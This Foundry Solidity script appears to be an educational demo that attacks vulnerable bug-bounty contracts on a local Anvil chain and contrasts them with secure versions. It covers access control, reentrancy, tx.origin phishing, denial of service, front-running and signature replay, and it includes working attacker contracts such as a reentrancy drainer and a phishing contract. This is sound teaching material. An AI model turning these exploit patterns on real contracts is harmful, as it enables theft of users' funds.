// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";

import {BountyRegistry as VulnRegistry} from "../src/vulnerable/BountyRegistry.sol";
import {BountyPayout as VulnPayout} from "../src/vulnerable/BountyPayout.sol";
import {BountySubmissions as VulnSubmissions} from "../src/vulnerable/BountySubmissions.sol";
import {BountyBatchPayout as VulnBatch} from "../src/vulnerable/BountyBatchPayout.sol";
import {BountyClaim as VulnClaim} from "../src/vulnerable/BountyClaim.sol";
import {BountyVoucherPayout as VulnVoucher} from "../src/vulnerable/BountyVoucherPayout.sol";

import {BountyRegistry as SecRegistry} from "../src/secure/BountyRegistry.sol";
import {BountyPayout as SecPayout} from "../src/secure/BountyPayout.sol";
import {BountySubmissions as SecSubmissions} from "../src/secure/BountySubmissions.sol";
import {BountyBatchPayout as SecBatch} from "../src/secure/BountyBatchPayout.sol";
import {BountyClaim as SecClaim} from "../src/secure/BountyClaim.sol";
import {BountyVoucherPayout as SecVoucher} from "../src/secure/BountyVoucherPayout.sol";

interface IBcWithdraw {
    function withdrawReward() external;
}

interface IBcApprove {
    function approveReport(uint256 id) external;
}

contract BcAttacker {
    IBcWithdraw public immutable payout;

    constructor(address _payout) {
        payout = IBcWithdraw(_payout);
    }

    function attack() external {
        payout.withdrawReward();
    }

    receive() external payable {
        if (address(payout).balance >= 1 ether) {
            payout.withdrawReward();
        }
    }
}

contract BcReverter {
    receive() external payable {
        revert("I refuse your ETH");
    }
}

contract BcPhishing {
    IBcApprove public immutable target;
    uint256 public immutable reportId;

    constructor(address _target, uint256 _reportId) {
        target = IBcApprove(_target);
        reportId = _reportId;
    }

    function claimGift() external {
        target.approveReport(reportId);
    }
}

// Uniquement des transactions REELLES sur Anvil.
// Les attaques bloquees sont prouvees par le test test/demo/EtherShieldDemo.t.sol
// ou jouees en direct avec `cast send` (elles echouent, donc ne peuvent pas etre diffusees).
contract DemoBroadcast is Script {
    // Cles PUBLIQUES d'Anvil (comptes de test #0 a #3) : aucune valeur reelle
    uint256 constant ADMIN_KEY = 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80;
    uint256 constant COMPANY_KEY = 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d;
    uint256 constant HUNTER_KEY = 0x5de4111afa1a4b94908f83103eb1f1706367c2e68ca870fc3fb9a804cdab365a;
    uint256 constant ATTACKER_KEY = 0x7c852118294e51e653712a81e05800f419141751be58f605c371e15141b007a6;

    address admin;
    address company;
    address hunter;
    address attacker;

    function _init() internal {
        require(block.chainid == 31337, "Anvil uniquement (reseau local)");
        if (block.number == 0) vm.roll(1); // Anvil neuf : bloc 0

        admin = vm.addr(ADMIN_KEY);
        company = vm.addr(COMPANY_KEY);
        hunter = vm.addr(HUNTER_KEY);
        attacker = vm.addr(ATTACKER_KEY);
    }

    // Les 6 failles d'un coup (a eviter si l'envoi pose probleme : voir les points d'entree ci-dessous)
    function run() external {
        _init();
        _accessControl();
        _reentrancy();
        _txOrigin();
        _denialOfService();
        _frontRunning();
        _signatureReplay();
    }

    // Points d'entree : UNE faille a la fois (option --sig)
    function accessControl() external {
        _init();
        _accessControl();
    }

    function reentrancy() external {
        _init();
        _reentrancy();
    }

    function txOrigin() external {
        _init();
        _txOrigin();
    }

    function denialOfService() external {
        _init();
        _denialOfService();
    }

    function frontRunning() external {
        _init();
        _frontRunning();
    }

    function signatureReplay() external {
        _init();
        _signatureReplay();
    }

    // ---------- 1. Access Control ----------

    function _accessControl() internal {
        console.log("--- 1. ACCESS CONTROL ---");

        vm.broadcast(ADMIN_KEY);
        VulnRegistry v = new VulnRegistry();
        vm.broadcast(COMPANY_KEY);
        v.createProgram{value: 5 ether}();
        vm.broadcast(ATTACKER_KEY);
        v.closeProgram(1);
        vm.broadcast(ATTACKER_KEY);
        v.setReward(1, 0);

        (, uint256 reward, bool active) = v.programs(1);
        console.log("[VULNERABLE] programme actif apres attaque :", active);
        console.log("[VULNERABLE] recompense restante (wei)     :", reward);
        console.log("Contrat VULNERABLE :", address(v));

        vm.broadcast(ADMIN_KEY);
        SecRegistry s = new SecRegistry();
        vm.broadcast(COMPANY_KEY);
        s.createProgram{value: 5 ether}();
        console.log("Contrat SECURE     :", address(s));
    }

    // ---------- 2. Reentrancy ----------

    function _reentrancy() internal {
        console.log("--- 2. REENTRANCY ---");

        vm.broadcast(ADMIN_KEY);
        VulnPayout vp = new VulnPayout();
        vm.broadcast(ATTACKER_KEY);
        BcAttacker atkV = new BcAttacker(address(vp));
        vm.startBroadcast(COMPANY_KEY);
        vp.depositReward{value: 5 ether}(hunter);
        vp.depositReward{value: 1 ether}(address(atkV));
        vm.stopBroadcast();

        console.log("Contrat avant attaque (ETH) :", address(vp).balance / 1 ether);
        vm.broadcast(ATTACKER_KEY);
        atkV.attack();
        console.log("Contrat apres attaque (ETH) :", address(vp).balance / 1 ether);
        console.log("Attaquant a vole (ETH)      :", address(atkV).balance / 1 ether);
        console.log("Contrat VULNERABLE :", address(vp));

        vm.broadcast(ADMIN_KEY);
        SecPayout sp = new SecPayout();
        vm.broadcast(ATTACKER_KEY);
        BcAttacker atkS = new BcAttacker(address(sp));
        vm.startBroadcast(COMPANY_KEY);
        sp.depositReward{value: 5 ether}(hunter);
        sp.depositReward{value: 1 ether}(address(atkS));
        vm.stopBroadcast();
        vm.broadcast(HUNTER_KEY);
        sp.withdrawReward(); // paiement legitime du hacker honnete

        console.log("Contrat SECURE     :", address(sp));
        console.log("Attaquant (secure) :", address(atkS));
    }

    // ---------- 3. tx.origin ----------

    function _txOrigin() internal {
        console.log("--- 3. TX.ORIGIN ---");

        vm.broadcast(ADMIN_KEY);
        VulnSubmissions vs = new VulnSubmissions();
        vm.broadcast(ATTACKER_KEY);
        uint256 idV = vs.submitReport(1);
        vm.broadcast(ATTACKER_KEY);
        BcPhishing phishV = new BcPhishing(address(vs), idV);
        vm.broadcast(ADMIN_KEY); // l'admin est trompe
        phishV.claimGift();

        (,, bool approvedV) = vs.reports(idV);
        console.log("[VULNERABLE] faux rapport valide :", approvedV);
        console.log("Contrat VULNERABLE :", address(vs));

        vm.broadcast(ADMIN_KEY);
        SecSubmissions ss = new SecSubmissions();
        vm.broadcast(ATTACKER_KEY);
        uint256 idS = ss.submitReport(1);
        vm.broadcast(ATTACKER_KEY);
        BcPhishing phishS = new BcPhishing(address(ss), idS);

        console.log("Contrat SECURE     :", address(ss));
        console.log("Contrat piege (secure) :", address(phishS));
    }

    // ---------- 4. Denial of Service ----------

    function _denialOfService() internal {
        console.log("--- 4. DENIAL OF SERVICE ---");

        vm.broadcast(ADMIN_KEY);
        VulnBatch vb = new VulnBatch();
        vm.broadcast(ATTACKER_KEY);
        BcReverter revV = new BcReverter();
        vm.startBroadcast(COMPANY_KEY);
        vb.depositReward{value: 1 ether}(hunter);
        vb.depositReward{value: 1 ether}(address(revV));
        vm.stopBroadcast();
        console.log("Fonds geles (ETH) :", address(vb).balance / 1 ether);
        console.log("Contrat VULNERABLE :", address(vb));

        vm.broadcast(ADMIN_KEY);
        SecBatch sb = new SecBatch();
        vm.broadcast(ATTACKER_KEY);
        BcReverter revS = new BcReverter();
        vm.startBroadcast(COMPANY_KEY);
        sb.depositReward{value: 1 ether}(hunter);
        sb.depositReward{value: 1 ether}(address(revS));
        vm.stopBroadcast();
        vm.broadcast(HUNTER_KEY);
        sb.withdrawReward(); // le hacker honnete est paye malgre l'attaquant

        console.log("Contrat SECURE     :", address(sb));
    }

    // ---------- 5. Front-running ----------

    function _frontRunning() internal {
        console.log("--- 5. FRONT-RUNNING ---");

        bytes32 finding = keccak256("SQL injection on /login");

        vm.broadcast(ADMIN_KEY);
        VulnClaim vc = new VulnClaim();
        vm.broadcast(COMPANY_KEY);
        vc.fund{value: 5 ether}();
        vm.broadcast(ATTACKER_KEY); // l'attaquant passe en premier
        vc.claim(finding);

        console.log("[VULNERABLE] prime volee par l'attaquant :", vc.finderOf(finding) == attacker);
        console.log("Contrat VULNERABLE :", address(vc));

        vm.broadcast(ADMIN_KEY);
        SecClaim sc = new SecClaim();
        vm.broadcast(COMPANY_KEY);
        sc.fund{value: 5 ether}();

        bytes32 salt = keccak256("hunter-secret-salt");
        bytes32 commitment = keccak256(abi.encode(finding, salt, hunter));

        vm.broadcast(HUNTER_KEY);
        sc.commit(commitment);
        vm.roll(block.number + 1); // simulation : un bloc plus tard
        vm.broadcast(HUNTER_KEY);
        sc.reveal(finding, salt);

        console.log("[SECURE] prime payee au hacker honnete :", sc.finderOf(finding) == hunter);
        console.log("Contrat SECURE     :", address(sc));
    }

    // ---------- 6. Signature Replay ----------

    function _signatureReplay() internal {
        console.log("--- 6. SIGNATURE REPLAY ---");
        _replayVulnerable();
        _replaySecure();
    }

    function _replayVulnerable() internal {
        vm.broadcast(ADMIN_KEY);
        VulnVoucher vv = new VulnVoucher(company);
        vm.broadcast(COMPANY_KEY);
        vv.fund{value: 5 ether}();

        bytes32 digest = vv.voucherDigest(hunter, 1 ether);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(COMPANY_KEY, digest);

        for (uint256 i = 0; i < 5; i++) {
            vm.broadcast(HUNTER_KEY);
            vv.claim(hunter, 1 ether, v, r, s);
        }

        console.log("[VULNERABLE] cagnotte restante (ETH) :", address(vv).balance / 1 ether);
        console.log("Contrat VULNERABLE :", address(vv));
    }

    function _signSecure(SecVoucher sv, uint256 deadline) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        (v, r, s) = vm.sign(COMPANY_KEY, sv.voucherDigest(hunter, 1 ether, 1, deadline));
    }

    function _replaySecure() internal {
        vm.broadcast(ADMIN_KEY);
        SecVoucher sv = new SecVoucher(company);
        vm.broadcast(COMPANY_KEY);
        sv.fund{value: 5 ether}();

        uint256 deadline = block.timestamp + 1 days;
        (uint8 v, bytes32 r, bytes32 s) = _signSecure(sv, deadline);

        vm.broadcast(HUNTER_KEY);
        sv.claim(hunter, 1 ether, 1, deadline, v, r, s); // paiement legitime, une seule fois

        console.log("[SECURE] cagnotte restante (ETH) :", address(sv).balance / 1 ether);
        console.log("Contrat SECURE     :", address(sv));
    }
}
